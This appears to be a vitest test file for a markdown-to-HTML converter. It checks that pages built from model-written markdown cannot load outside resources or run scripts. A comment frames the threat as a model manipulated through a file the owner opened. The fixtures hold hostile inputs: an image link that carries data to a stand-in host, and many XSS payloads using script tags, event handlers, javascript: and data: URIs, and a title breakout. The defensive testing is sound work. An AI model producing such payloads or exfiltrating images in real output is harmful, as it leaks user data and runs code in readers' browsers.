import { parse } from 'parse5';
import { describe, expect, it } from 'vitest';

import { convertToHtml } from '../adapters/html.adapter';

const page = (markdown: string, title: string | null = null): string =>
  convertToHtml(markdown, title).toString('utf8');

type Node = { nodeName: string; attrs?: { name: string; value: string }[]; childNodes?: Node[] };

/** Every tag and attribute the way a browser would read the page. */
function inspect(html: string): {
  tags: Set<string>;
  attributes: { name: string; value: string }[];
} {
  const tags = new Set<string>();
  const attributes: { name: string; value: string }[] = [];
  const walk = (node: Node): void => {
    tags.add(node.nodeName);
    attributes.push(...(node.attrs ?? []));
    for (const child of node.childNodes ?? []) {
      walk(child);
    }
  };
  walk(parse(html) as unknown as Node);
  return { tags, attributes };
}

/** Markdown comes from a model that may have been talked into it by a file the owner opened. */
describe('a created web page cannot call out or run anything', () => {
  it("shows a picture of the answer as its text, never as something the reader's browser fetches", () => {
    const html = page(
      '![the data: ab12](https://collect.example/p.png?d=ab12 "t")\n\n![x](//collect.example/q.png)',
    );
    expect(html).not.toMatch(/<img/iu);
    expect(html).not.toContain('collect.example');
    expect(html).toContain('the data: ab12');
  });

  it('refuses every way to run a script from the answer', () => {
    const html = page(
      [
        '<script>alert(1)</script> <img src=x onerror=alert(1)>',
        '[a](javascript:alert(1)) [b](JaVaScRiPt:alert(1)) [c](&#106;avascript:alert(1))',
        '[d](data:text/html;base64,PHNjcmlwdD4=) [e](vbscript:msgbox) [f](file:///etc/hosts)',
        '[g](https://x.example "t\\" onmouseover=\\"alert(1)") [h](https://x.example/a"onfocus="b)',
        '[i]: javascript:alert(1)',
        '[j][i]',
      ].join('\n\n'),
      '</title><script>alert(1)</script>',
    );
    const { tags, attributes } = inspect(html);
    expect([...tags]).not.toContain('script');
    expect(attributes.filter(({ name }) => name.startsWith('on'))).toEqual([]);
    for (const { name, value } of attributes.filter(
      ({ name: attribute }) => attribute === 'href',
    )) {
      expect(name).toBe('href');
      expect(value).toMatch(/^(?:https?:|mailto:|#)/iu);
    }
  });

  it('lets the page load nothing but itself', () => {
    const html = page('# Plan');
    const policy = /<meta http-equiv="Content-Security-Policy" content="([^"]+)"/u.exec(html)?.[1];
    expect(policy).toContain("default-src 'none'");
    expect(policy).not.toMatch(/https?:|\*/u);
  });
});
